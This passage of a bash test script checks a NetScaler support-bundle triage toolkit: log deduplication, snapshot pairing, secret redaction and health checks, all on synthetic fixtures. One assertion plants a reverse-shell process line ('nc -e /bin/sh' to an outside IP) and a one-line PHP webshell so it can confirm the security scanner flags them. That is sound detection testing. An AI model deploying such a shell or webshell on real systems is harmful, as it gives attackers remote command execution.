        echo "[FAIL] [ADV-DATED-PY-AF-LOGS] 04_recent_logs.txt missed dated postgres, cve_upgrade, .1.gz Python, or AppFlow logs!"
        FAIL=$((FAIL + 1))
    fi

    mpx_appfw_sec=$(awk '/>>> LOG SECTION: APPFW/,/>>> LOG SECTION: AAA/' "$mpx_log04" 2>/dev/null)
    if echo "$mpx_appfw_sec" | grep -q "Dec 25 09:00:00 -> Dec 25 10:00:00" && echo "$mpx_appfw_sec" | grep -q "ns.log.0:1:" && ! echo "$mpx_appfw_sec" | grep -q "$ADV_DIR"; then
        echo "[PASS] [ADV-DEDUP-CHRONO] 04_recent_logs.txt timestamps flow chronologically (09:00 -> 10:00) with short basename:lineno:."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-DEDUP-CHRONO] 04_recent_logs.txt timestamp order inverted or full abs path leaked!"
        FAIL=$((FAIL + 1))
    fi

    pipe_cnt=$(bash -i -c "unset _NS_REC_ACTIVE; _NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; seq 1 600 | _nspage" </dev/null 2>/dev/null | wc -l | tr -d ' ')
    if [ "$pipe_cnt" = "600" ]; then
        echo "[PASS] [ADV-NSPAGE-PIPE] _nspage bypassed less on piped 600-line non-TTY output."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NSPAGE-PIPE] _nspage failed on piped 600-line output (got $pipe_cnt lines)!"
        FAIL=$((FAIL + 1))
    fi

    leaked=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; nsusage workflow >/dev/null; cd '$H_MPX' && nstriage -q >/dev/null && nscerts >/dev/null && nsdiff -q >/dev/null; for fn in _step _inv_add _log_dedup_section _nsu_workflow _nsdiff_classify _show_chain_and_bindings _nsmatch_render; do type \$fn >/dev/null 2>&1 && echo \$fn; done" </dev/null 2>/dev/null)
    if [ -z "$leaked" ]; then
        echo "[PASS] [ADV-NO-LEAK] Zero inner helper functions leaked into global interactive shell."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NO-LEAK] Leaked inner helper function(s): $leaked"
        FAIL=$((FAIL + 1))
    fi

    # Assert 11 & 12: nsmatch nitro.log noise/rotation fix + ADC-only Same-Node Snapshots pairing
    SN_DIR="$TMP_BASE/same_node_case"
    SN_OLD="$SN_DIR/collector_P_172.16.1.6_15Dec2026_06_00"
    SN_NEW="$SN_DIR/collector_P_172.16.1.6_24Dec2026_13_18"
    mkdir -p "$SN_OLD"/{nsconfig,shell,var/log} "$SN_NEW"/{nsconfig,shell,var/log}
    printf "#NS14.1 Build 73.49\nset ns config -IPAddress 172.16.1.6 -netmask 255.255.255.0\n" > "$SN_OLD/nsconfig/ns.conf"
    printf "#NS14.1 Build 73.66\nset ns config -IPAddress 172.16.1.6 -netmask 255.255.255.0\n" > "$SN_NEW/nsconfig/ns.conf"
    echo "Tue Dec 15 06:00:00 UTC 2026" > "$SN_OLD/shell/date.out"
    echo "Thu Dec 24 13:18:00 UTC 2026" > "$SN_NEW/shell/date.out"
    # Create an old nitro.log.6 with an old error + active nitro.log with 20 ADM_User Success lines + 1 real ERROR
    echo 'Dec 15 06:59:00 ns httpd: [10] User admin - ADM_User CONSOLE_ONPREM_SERVER - Remote_ip 203.199.56.2 - Status "{ \"errorcode\": 9999, \"severity\": \"ERROR\" }"' > "$SN_NEW/var/log/nitro.log.6"
    echo 'Dec 24 11:58:00 ns httpd: [11] User admin - ADM_User CONSOLE_ONPREM_SERVER - Remote_ip 203.199.56.2 - Status "{ \"errorcode\": 2626, \"message\": \"Real nitro failure\", \"severity\": \"ERROR\" }"' > "$SN_NEW/var/log/nitro.log"
    for k in $(seq 1 20); do
        printf 'Dec 24 11:59:%02d ns httpd: [12] User admin - ADM_User CONSOLE_ONPREM_SERVER - Remote_ip 203.199.56.2 - Method GET - Status "Success"\n' "$k" >> "$SN_NEW/var/log/nitro.log"
    done

    out_sn=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$SN_DIR' && nsmatch" </dev/null 2>&1)
    if echo "$out_sn" | grep -q "Same-Node Snapshots" && echo "$out_sn" | grep -q "NS14.1 Build 73.49 -> NS14.1 Build 73.66" && ! echo "$out_sn" | grep -q "Console & Agent Side"; then
        echo "[PASS] [ADV-NSMATCH-PAIR] nsmatch detected Same-Node Snapshots, highlighted firmware jump & skipped empty MPS block."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NSMATCH-PAIR] nsmatch failed Same-Node Snapshots / firmware jump / empty MPS skip!"
        FAIL=$((FAIL + 1))
    fi

    if echo "$out_sn" | grep -q "CONSOLE_ONPREM_SERVER @ 203.199.56.2 | Last OK: Dec 24 11:59:20" && echo "$out_sn" | grep -q "Real nitro failure" && ! echo "$out_sn" | grep -q "nitro.log.6" && ! echo "$out_sn" | grep -q 'Status "Success"'; then
        echo "[PASS] [ADV-NSMATCH-NITRO] nsmatch summarized API pollers, surfaced real ERROR over Success chatter & used newest nitro.log."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NSMATCH-NITRO] nsmatch nitro.log poller summary, error filter, or newest-first ordering failed!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 13-18: Console real-world fixes (DD Mon YY dedup + 600-char cap, DbCorruptionCheck healthy,
    #               mpshealth PG disk_usage + idle postgres, mpslic JWT strip, mpscve ns.csv columns,
    #               nstriage single [TELEMETRY] + no debugger_on_panic)
    CON_ADV="$TMP_BASE/console_adv_case/NetScaler_Console_172.16.3.20_14.1-74.34_19Nov2026.mps"
    mkdir -p "$CON_ADV"/{mps,shell,var/log,var/nslog,var/mps/log,var/mps/mpsdb,var/mps/nstelemetry}
    echo "14.1-74.34" > "$CON_ADV/mps/version.conf"
    echo "-- sql" > "$CON_ADV/var/mps/adm_db_schema_dump.sql"
    echo "Thu Nov 19 13:53:47 UTC 2026" > "$CON_ADV/shell/date.out"
    printf "Total DB Size: 84 GB\n\naf_small size: 0 bytes\naf_huge size: 52 GB\naf_med size: 1200 MB\n" > "$CON_ADV/shell/disk_usage.txt"
    printf "root 10 0.0 0.1 postgres: adm adm 127.0.0.1 idle\nroot 11 0.0 0.1 postgres: adm adm 127.0.0.1 idle\nroot 12 0.0 0.5 mas_inventory\n" > "$CON_ADV/shell/ps-aluxwr.out"
    echo "debug.debugger_on_panic: 0 -> 1" > "$CON_ADV/var/nslog/dmesg.boot"
    echo "Nov 19 10:00:00 adm initmas: setting up /sbin/reboot wrapper" > "$CON_ADV/var/log/messages"
    printf 'Table is healthy: "Owner"."af_ssl_error_l4p_w26"\nTable is healthy: "Owner"."af_http_error_l4p_w26"\n' > "$CON_ADV/var/mps/log/DbCorruptionCheck.log"
    echo "Nov 19 10:00:00 pg_ctl: FATAL: lock file \"postmaster.pid\" already exists" > "$CON_ADV/var/mps/log/pg_ctl.log"
    echo "Nov 19 10:00:00 ERROR telemetry upload failed" > "$CON_ADV/var/mps/log/nstelemetry.log"
    echo "tok" > "$CON_ADV/var/mps/nstelemetry/telemetry_execution_token.txt"
    printf "nsip,hostname,nstype,plt_bw_total,activation_status,adm_signed_token\n10.1.1.1,adc1,VPX,1000,Active,EYJhbGciOiJSUzI1NiJ9_SUPER_LONG_JWT_SECRET_BLOB_SHOULD_BE_OMITTED\n" > "$CON_ADV/var/mps/mpsdb/las_license_device.csv"
    printf "id,password,ip_address,hostname,version,instance_state\n1,SECRET_PASS_123,10.1.1.1,adc1,NS14.1-74.34,Up\n" > "$CON_ADV/var/mps/mpsdb/ns.csv"
    printf '19 Oct 26 05:26:23.258 [#220] [Error] Poll failed for 10.1.1.1\n19 Oct 26 05:27:24.999 [#315] [Error] Poll failed for 10.1.1.2\n' > "$CON_ADV/var/mps/log/mps_inventory.log"
    big_pad=$(printf 'A%.0s' $(seq 1 1200))
    printf '19 Oct 26 05:28:00.111 [Error] Big payload: %s\n' "$big_pad" >> "$CON_ADV/var/mps/log/mps_inventory.log"

    out_dedup=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cat '$CON_ADV/var/mps/log/mps_inventory.log' | _ns_smart_dedup 5000 500" </dev/null 2>&1)
    if echo "$out_dedup" | grep -q "\[     2 hits\] (19 Oct 26 05:26:23 -> 19 Oct 26 05:27:24)" && echo "$out_dedup" | grep -q "\[truncated from "; then
        echo "[PASS] [ADV-CON-DEDUP] DD Mon YY + [#PID] collapsed cleanly & oversized line truncated."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-CON-DEDUP] DD Mon YY dedup or oversized line truncation failed!"
        FAIL=$((FAIL + 1))
    fi

    out_ct=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$CON_ADV' && nstriage -q" </dev/null 2>&1)
    if ! echo "$out_ct" | grep -q "PostgreSQL/PGXL FATAL/corruption" && ! echo "$out_ct" | grep -q "debugger_on_panic" && ! echo "$out_ct" | grep -q "\[WARNING\].*Telemetry:" && echo "$out_ct" | grep -q "\[TELEMETRY\] FAILING"; then
        echo "[PASS] [ADV-CON-TRIAGE] Zero false DB CRITICAL on healthy tables/postmaster.pid, no debugger_on_panic & single [TELEMETRY] line."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-CON-TRIAGE] Console nstriage had false DB CRITICAL, debugger_on_panic, or duplicate [TELEMETRY]!"
        FAIL=$((FAIL + 1))
    fi

    out_mh=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$CON_ADV' && mpshealth" </dev/null 2>&1)
    if echo "$out_mh" | grep -q "Postgres idle backends: 2" && echo "$out_mh" | grep -q "mas_inventory" && echo "$out_mh" | grep -A 3 "Total DB Size: 84 GB" | grep -q "af_huge size: 52 GB"; then
        echo "[PASS] [ADV-CON-HEALTH] mpshealth sorted PG disk_usage.txt descending & collapsed idle postgres backends."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-CON-HEALTH] mpshealth PG disk_usage sorting or idle postgres collapse failed!"
        FAIL=$((FAIL + 1))
    fi

    out_ml=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$CON_ADV' && mpslic" </dev/null 2>&1)
    if echo "$out_ml" | grep -q "10.1.1.1" && ! echo "$out_ml" | grep -q "SUPER_LONG_JWT_SECRET_BLOB"; then
        echo "[PASS] [ADV-CON-LIC] mpslic formatted las_license_device.csv cleanly without raw JWT blob."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-CON-LIC] mpslic leaked raw JWT blob or dropped device row!"
        FAIL=$((FAIL + 1))
    fi

    out_mc=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$CON_ADV' && mpscve" </dev/null 2>&1)
    if echo "$out_mc" | grep -q "NS14.1-74.34" && ! echo "$out_mc" | grep -q "SECRET_PASS_123"; then
        echo "[PASS] [ADV-CON-CVE] mpscve extracted ns.csv IP/version cleanly without exposing password."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-CON-CVE] mpscve leaked password column or missed NS14.1-74.34!"
        FAIL=$((FAIL + 1))
    fi

    out_nb=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$CON_ADV' && nsboot" </dev/null 2>&1)
    if ! echo "$out_nb" | grep -qE "debugger_on_panic|initmas:"; then
        echo "[PASS] [ADV-CON-BOOT] nsboot excluded benign debugger_on_panic & initmas reboot wrapper noise."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-CON-BOOT] nsboot still printed debugger_on_panic or initmas noise!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 19: _ns_telemetry_verdict ignores [Debug] / .407 ms / healthy NITRORESP "errorcode": 0
    TV_OK_DIR="$TMP_BASE/tv_ok_case/NetScaler_Console_10.30.1.40_14.1_26Dec2026.mps"
    mkdir -p "$TV_OK_DIR"/{mps,var/mps/log,var/mps/mpsdb,var/mps/nstelemetry}
    echo "14.1" > "$TV_OK_DIR/mps/version.conf"
    echo "-- sql" > "$TV_OK_DIR/var/mps/adm_db_schema_dump.sql"
    echo "tok123" > "$TV_OK_DIR/var/mps/nstelemetry/telemetry_execution_token.txt"
    printf '19 Nov 26 10:00:00.407 [Debug] GraphQL 200 OK\nNITRORESP : { "errorcode": 0, "message": "Done", "severity": "NONE" }\n' > "$TV_OK_DIR/var/mps/log/nstelemetry.log"
    out_tv=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$TV_OK_DIR' && nstriage -q" </dev/null 2>&1)
    if echo "$out_tv" | grep -q "\[TELEMETRY\] OK"; then
        echo "[PASS] [ADV-TV-NOFALSE] _ns_telemetry_verdict returned OK on .407 ms [Debug] + healthy NITRORESP."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-TV-NOFALSE] _ns_telemetry_verdict falsely flagged .407 ms [Debug] or healthy NITRORESP!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 20: nstriage Branch B sorts PostgreSQL disk_usage.txt descending (af_huge 52 GB visible)
    if echo "$out_ct" | grep -q "af_huge size: 52 GB"; then
        echo "[PASS] [ADV-CON-TRIAGE-DU] nstriage Branch B sorted PostgreSQL disk_usage.txt descending."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-CON-TRIAGE-DU] nstriage Branch B did not sort PostgreSQL disk_usage.txt!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 21: mpshealth zero-postgres-idle must NOT throw bash integer expression expected
    NO_PG_AGT="$TMP_BASE/nopg_case/NetScaler_ADM_Agent_cloud_10.40.1.50_26Dec2026_10_00_00"
    mkdir -p "$NO_PG_AGT"/{mps,mpsconfig/.lmp,shell,var/mps/log,var/sdc/log}
    echo "14.1" > "$NO_PG_AGT/mps/version.conf"
    touch "$NO_PG_AGT/mpsconfig/.lmp/agent"
    echo "root 100 0.0 0.5 /var/python/bin/gunicorn" > "$NO_PG_AGT/shell/ps-aluxwr.out"
    echo "root 101 0.0 0.1 /var/mastools/bin/mastools_monit.sh" >> "$NO_PG_AGT/shell/ps-aluxwr.out"
    echo "sh: /mps/db_table_size: not found" > "$NO_PG_AGT/shell/disk_usage.txt"
    printf '2026-12-26 10:00:00 [INFO] CPU=12.4%% RAM=44.1%% health ok\n2026-12-26 10:05:00 [ERROR] self-heal restart triggered\n' > "$NO_PG_AGT/var/mps/log/agent_self_healing.log"

    out_nopg=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NO_PG_AGT' && mpshealth" </dev/null 2>&1)
    if ! echo "$out_nopg" | grep -q "integer expression expected" && echo "$out_nopg" | grep -q "N/A (not collected"; then
        echo "[PASS] [ADV-AGT-INT-DU] mpshealth produced zero integer errors & cleanly handled missing db_table_size."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-AGT-INT-DU] mpshealth threw integer error or raw db_table_size not found!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 22: _ns_list_rotated_logs skips .0.gz when .0 already exists (no 2x duplicate scan)
    DUP_DIR="$TMP_BASE/dup_rot_test"
    mkdir -p "$DUP_DIR"
    echo "a" > "$DUP_DIR/ns.log"
    echo "b" > "$DUP_DIR/ns.log.0"
    echo "b" | gzip -c > "$DUP_DIR/ns.log.0.gz"
    rot_cnt=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; _ns_list_rotated_logs '$DUP_DIR' 'ns.log' 5 | wc -l | tr -d ' '" </dev/null 2>/dev/null)
    if [ "$rot_cnt" = "2" ]; then
        echo "[PASS] [ADV-ROT-NODUP] _ns_list_rotated_logs skipped ns.log.0.gz when ns.log.0 existed (count=2)."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-ROT-NODUP] _ns_list_rotated_logs double-counted .0 and .0.gz (count=$rot_cnt)!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 23: nsdiff -q treats Last Config Saved (18:32:26) >= Last Config Changed (18:32:25) as OK (rc=0)
    SAV_OK="$TMP_BASE/saved_ok_case/collector_P_10.40.1.10_26Dec2026_10_00"
    mkdir -p "$SAV_OK"/{nsconfig,shell,var/log}
    printf "#NS14.1 Build 66.62\nset ns config -IPAddress 10.40.1.10\n" > "$SAV_OK/nsconfig/ns.conf"
    printf "#NS14.1 Build 66.62\nset ns config -IPAddress 10.40.1.10\nset ssl parameter -defaultProfile ENABLED\n" > "$SAV_OK/shell/ns_running_config.conf"
    printf "exec: show ns info\n    Last Config Changed Time: Fri Dec 25 18:32:25 2026\n    Last Config Saved Time: Fri Dec 25 18:32:26 2026\n" > "$SAV_OK/shell/showcmds.txt"
    bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$SAV_OK' && nsdiff -q >/dev/null" </dev/null 2>/dev/null
    if [ $? -eq 0 ]; then
        echo "[PASS] [ADV-NSDIFF-SAVEDGT] nsdiff -q treated Saved (18:32:26) >= Changed (18:32:25) as OK (rc=0)."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NSDIFF-SAVEDGT] nsdiff -q falsely flagged Saved 1s after Changed as unsaved drift!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 24: nssec v2 whitelists gunicorn/mastools_monit.sh AND catches real reverse shell + webshell
    out_sec_clean=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NO_PG_AGT' && nssec" </dev/null 2>&1)
    if echo "$out_sec_clean" | grep -q "NSSEC VERDICT: ALL CLEAR" && ! echo "$out_sec_clean" | grep -q "gunicorn"; then
        echo "[PASS] [ADV-NSSEC-WL] nssec v2 whitelisted gunicorn & mastools_monit.sh cleanly."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NSSEC-WL] nssec v2 falsely flagged whitelisted Agent binaries!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 25: nssec v2 flags real attacker IOCs (nc -e reverse shell + LogonPoint webshell)
    IOC_ADC="$TMP_BASE/ioc_case/collector_P_10.40.1.11_26Dec2026_10_00"
    mkdir -p "$IOC_ADC"/{nsconfig,shell,var/log,netscaler/logon/LogonPoint}
    echo "#NS14.1 Build 66.62" > "$IOC_ADC/nsconfig/ns.conf"
    echo "root 999 0.0 0.1 nc -e /bin/sh 198.51.100.5 4444" > "$IOC_ADC/shell/ps-aluxHwr.out"
    echo "<?php system(\$_GET['c']); ?>" > "$IOC_ADC/netscaler/logon/LogonPoint/shell.php"
    out_sec_ioc=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$IOC_ADC' && nssec" </dev/null 2>&1)
    if echo "$out_sec_ioc" | grep -q "NSSEC VERDICT: REVIEW REQUIRED" && echo "$out_sec_ioc" | grep -q "nc -e" && echo "$out_sec_ioc" | grep -q "shell.php"; then
        echo "[PASS] [ADV-NSSEC-IOC] nssec v2 caught real reverse shell (nc -e) & LogonPoint webshell (shell.php)."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-NSSEC-IOC] nssec v2 missed reverse shell or LogonPoint webshell!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 26: Monitor Flaps ignores ns_cleanup & telemetry_orchestrator.py in notice.log
    echo "Dec 26 10:00:00 ns ns_cleanup: service cleanup UP" > "$SAV_OK/var/log/notice.log"
    echo "Dec 26 10:01:00 ns telemetry_orchestrator.py: monitor DOWN" >> "$SAV_OK/var/log/notice.log"
    out_mon_clean=$(bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$SAV_OK' && nstriage -q" </dev/null 2>&1)
    if ! echo "$out_mon_clean" | grep -qE "ns_cleanup|telemetry_orchestrator"; then
        echo "[PASS] [ADV-MON-TIGHT] nstriage Monitor Flaps excluded ns_cleanup & telemetry_orchestrator.py."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-MON-TIGHT] nstriage Monitor Flaps leaked ns_cleanup or telemetry_orchestrator.py!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 27: agent_self_healing.log excludes [INFO] CPU/RAM spam in nsdeep 04_recent_logs
    bash -i -c "_NS_QUIET_LOAD=1 source '$TARGET_LOADER' >/dev/null 2>&1; cd '$NO_PG_AGT' && nsdeep -q" </dev/null >/dev/null 2>&1
    ash_log04=$(find "$TMP_BASE/nopg_case" -name "*_04_recent_logs.txt" 2>/dev/null | head -n 1)
    if [ -s "$ash_log04" ] && grep -q "self-heal restart triggered" "$ash_log04" && ! grep -q "CPU=12.4%" "$ash_log04"; then
        echo "[PASS] [ADV-ASH-NOINFO] agent_self_healing.log excluded [INFO] CPU/RAM spam & kept [ERROR]."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-ASH-NOINFO] agent_self_healing.log leaked [INFO] spam or missed [ERROR]!"
        FAIL=$((FAIL + 1))
    fi

    # Assert 28: Smart filename prefixing verified on numeric case root (101999999_<Node>_01..04)
    if [ -f "$CASE_DIR/101999999_triage/101999999_00_cross_bundle_match.txt" ] && [ -f "$CASE_DIR/101999999_triage/P-10.10.1.10-24Dec2026_12_00/101999999_P-10.10.1.10-24Dec2026_12_00_01_nstriage_report.txt" ]; then
        echo "[PASS] [ADV-SMART-NAMES] Smart <CASE>_<Node>_01..05 filename prefixing verified."
        PASS=$((PASS + 1))
    else
        echo "[FAIL] [ADV-SMART-NAMES] Smart filename prefixing missing!"
        FAIL=$((FAIL + 1))
    fi

    echo -e "\n================================================================================"
    echo "DRY-RUN SUMMARY: PASS=$PASS | FAIL=$FAIL | SKIP=$SKIP"
    echo "================================================================================"
} > "$REPORT_FILE" 2>&1

cat "$REPORT_FILE"
[ "$FAIL" -eq 0 ] && [ "$SKIP" -eq 0 ]
